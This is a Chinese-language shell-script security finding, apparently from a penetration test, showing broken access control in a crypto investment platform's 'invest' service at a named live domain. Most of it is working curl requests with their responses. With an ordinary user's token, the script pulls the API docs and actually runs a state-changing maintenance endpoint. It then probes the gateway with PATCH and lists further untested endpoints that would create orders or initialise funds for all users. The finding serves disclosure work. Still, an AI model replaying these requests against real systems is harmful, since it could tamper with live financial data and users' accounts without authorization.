# BitradeX invest 运维接口缺角色校验（普通用户可执行）
# finding_id=285 / task#7 / 2026-11-04
# 目标：https://app.bitradex.ai  （invest 微服务，Spring Cloud Gateway）
# 前提：任意普通用户 accessToken（accountLevel=1）；不带 user-id 头；限速 >=3s

BASE='https://app.bitradex.ai'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1'
TOKEN='<REDACTED>'          # 普通用户 accessToken（JWT）
H=(-sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $TOKEN" -H 'device: app' -H 'lang: en')

# ---- 0) 前置确认：token 有效且是普通账户、invest 服务已开通 ----
curl "${H[@]}" "$BASE/v1/invest/account/info"
# => 200 {"code":0,"msg":"Success.","data":{"accountId":<uid>,"userId":<uid>,"state":0}}

# ---- 1) 取接口契约（普通用户可读，openapi 无 securitySchemes）----
curl "${H[@]}" "$BASE/v1/invest/v3/api-docs" -o docs_invest.json
# 131 paths；从中筛出 product/*、cronjob/* 等运维语义路径

# ---- 2) 鉴权闸门对照 ----
# 2a 带 token → 200 业务成功（真正执行了刷数接口）
curl "${H[@]}" "$BASE/v1/invest/product/updateOrderNumByReal"
# => 200 {"code":0,"msg":"Success.","msgInfo":{"template":"Success."},"data":{},"ts":...}
# 2b 去掉 token → 401，说明唯一闸门是登录态，没有管理员角色/内部来源校验
curl -sk --noproxy '*' -A "$UA" "$BASE/v1/invest/product/updateOrderNumByReal"
# => 200 {"code":401,"msg":"Token expire."}

# ---- 3) 无副作用探路：用无 handler 的 PATCH 判断「路由存在且已过网关鉴权」----
curl -sk --noproxy '*' -X PATCH -A "$UA" \
     -H "Authorization: Bearer $TOKEN" -H 'device: app' -H 'lang: en' \
     "$BASE/v1/invest/product/updateOrderNumByReal"
# => 200 184B {"code":1,"msg":"The system is busy, please try again later.","data":{}}  = 业务兜底，已进入服务层
# 对照（被网关拦）：
curl "${H[@]}" "$BASE/v1/invest/internal/orders/getTeamProfitByUsers"   # => {"code":499,"msg":"Illegal request."}
curl "${H[@]}" "$BASE/v1/invest/zzz/foo"                               # => HTTP 404 Not Found

# ---- 4) 执行前后零影响举证（只读）----
curl "${H[@]}" "$BASE/v1/invest/productorder/list"      # 期望仍 {"items":[],"totalCount":0}
curl "${H[@]}" "$BASE/v1/invest/account/info"
curl "${H[@]}" "$BASE/v1/invest/product/statisticsinfo" # totalUsers 不变

# ------------------------------------------------------------------
# 同批通过网关过滤（PATCH 均 200/184B 业务兜底）的 23 条非 /internal 运维路径
# 其中标注 [危险] 的会为全量用户真实建单或初始化资金字段，本轮未调用
#   GET  /v1/invest/product/updateOrderNumByReal              <- 已实测执行成功（code:0）
#   POST /v1/invest/product/addprofit                [危险]  日利率订单生成
#   POST /v1/invest/product/addfutureorder           [危险]  日合约订单生成
#   POST /v1/invest/product/addfutureconfig          [危险]  合约参数写入
#   *    /v1/invest/cronjob/orders/*                 [危险]  订单定时任务集合
#   *    /v1/invest/cronjob/product_order_initializer/* [危险] 产品订单初始化
#   （其余路径见原始落盘 /opt/artex/data/tasks/7/i8574/*.json）
#
# 结论口径：已确认 = 运维接口未做角色鉴权、普通用户可执行（完整性影响，非直接资金写入）；
# 危险接口的「普通用户可执行」为同控制器/同标签推断（inferred），未实测。
